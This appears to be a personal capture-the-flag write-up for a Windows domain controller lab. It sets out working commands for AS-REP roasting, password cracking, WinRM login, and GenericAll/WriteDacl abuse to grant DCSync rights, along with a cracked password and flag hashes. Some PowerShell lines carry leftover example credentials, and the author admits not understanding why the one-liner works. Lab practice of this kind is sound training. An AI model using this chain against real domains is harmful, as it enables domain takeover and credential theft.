# Enumeration

| Property              | Value        |
| --------------------- | ------------ |
| IP                    | 10.10.10.161 |
| OS family             | Windows      |
| Ports                 | DC ports     |
| Domain                | htb.local    |
| Hostname              |              |
| Web server            |              |
| Web server language   |              |
| Web server frameworks |              |

## Foothold
Initial enumeration
- Interesting ports:

RPC
- Found interesting users

Commands
```bash
smbclient -U 'guest%' -L $ip  # And other variations, but no luck
enum4linux-ng -A $ip

rpcclient -U '' -N $ip  # Works. Turns out the creds are separate from smbclient!
enumdomusers
enumdomgroups  # Interesting: test, Service Accounts, Privileged IT Accounts, Domain Admins, DnsAdmins
queryuser $rid
querygroupmem $rid
querygroupmem 0x200  # Domain admins: administrator
querygroupmem 0x47c  # Service Accounts: svc-aflresco
querygroupmem 0x47d  # Privileged IT accounts: svc-aflresco

impacket-GetNPUsers -dc-ip $ip -usersfile users.txt htb.local/  # svc-alfresco doesn't have preauth set -> can try to ASREP-roast
john --format=krb5asrep --wordlist=$ROCKYOU lucinda_asrep_hash.txt  # svc-alfresco:s3rvice
evil-winrm -i $ip -u $user -p $pass
```
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |
Logged in as `svc-alfresco`
- `bloodhound-ce-python -d $dom -u $user -p $pass -dc $dom --zip -c All -ns $ip` and Bloodhound path from svc-alfresco to domain admins tells us:
	- We have `GenericAll` over the group `Exchange Windows Permissions`
	- `Exchange Windows Permissions` has `WriteDacl` on the domain

Commands
```bash
bloodhound-ce-python -d $dom -u $user -p $pass -dc $dom --zip -c All -ns $ip

# Exploiting GenericAll over a group by adding our owned user to it
net rpc group addmem "Exchange Windows Permissions" "svc-alfresco" -U "$dom"/"$user"%"$pass" -S "$ip"  # Confirm with `net group $groupName`

# Exploiting WriteDacl on the domain by executing a DCSync -> might need perms
## Giving permissions on the target using PowerShell
. ./powerview.ps1
$SecPassword = ConvertTo-SecureString 's3rvice' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('TESTLAB\dfm.a', $SecPassword)
Add-DomainObjectAcl -Credential $Cred -TargetIdentity testlab.local -Rights DCSync

# Both exploits in PowerShell
$SecPassword = ConvertTo-SecureString 's3rvice' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('TESTLAB\dfm.a', $SecPassword)
Add-DomainGroupMember -Identity 'Exchange Windows Permissions' -Members 'svc-alfresco' -Credential $Cred

net group "Exchange Windows Permissions" svc-alfresco /add /domain
$SecPassword = ConvertTo-SecureString 's3rvice' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('TESTLAB\dfm.a', $SecPassword)
Add-DomainObjectAcl -Credential $Cred -TargetIdentity testlab.local -Rights DCSync

# One-liner that works for some reason I don't understand yet -> has something to do with the credentials needing to be refreshed and passed after adding yourself to the group
Add-DomainGroupMember -Identity 'Exchange Windows Permissions' -Members svc-alfresco; $username = "htb\svc-alfresco"; $password = "s3rvice"; $secstr = New-Object -TypeName System.Security.SecureString; $password.ToCharArray() | ForEach-Object {$secstr.AppendChar($_)}; $cred = new-object -typename System.Management.Automation.PSCredential -argumentlist $username, $secstr; Add-DomainObjectAcl -Credential $Cred -PrincipalIdentity 'svc-alfresco' -TargetIdentity 'HTB.LOCAL\Domain Admins' -Rights DCSync
```

# Data
Users

| Username | Password  | Hash | Email | Comments |
| -------- | --------- | ---- | ----- | -------- |
| lucinda  | `s3rvice` |      |       |          |
|          |           |      |       |          |
|          |           |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | fc8bc0928dbe4fdfc046860029e77f19 |
| -------- | -------------------------------- |
| root.txt | 57d2ebe03bedaf5bc4c1eae9a2001b41 |
# Lessons learned
Misc
- `rpcclient` also worth enumerating with even if `smbclient` fails with all guest creds
- `nxc ldap $ip` without authentication can also list `-users` and `--groups`
- TODO: Document AD GenericAll and WriteDacl exploitation later
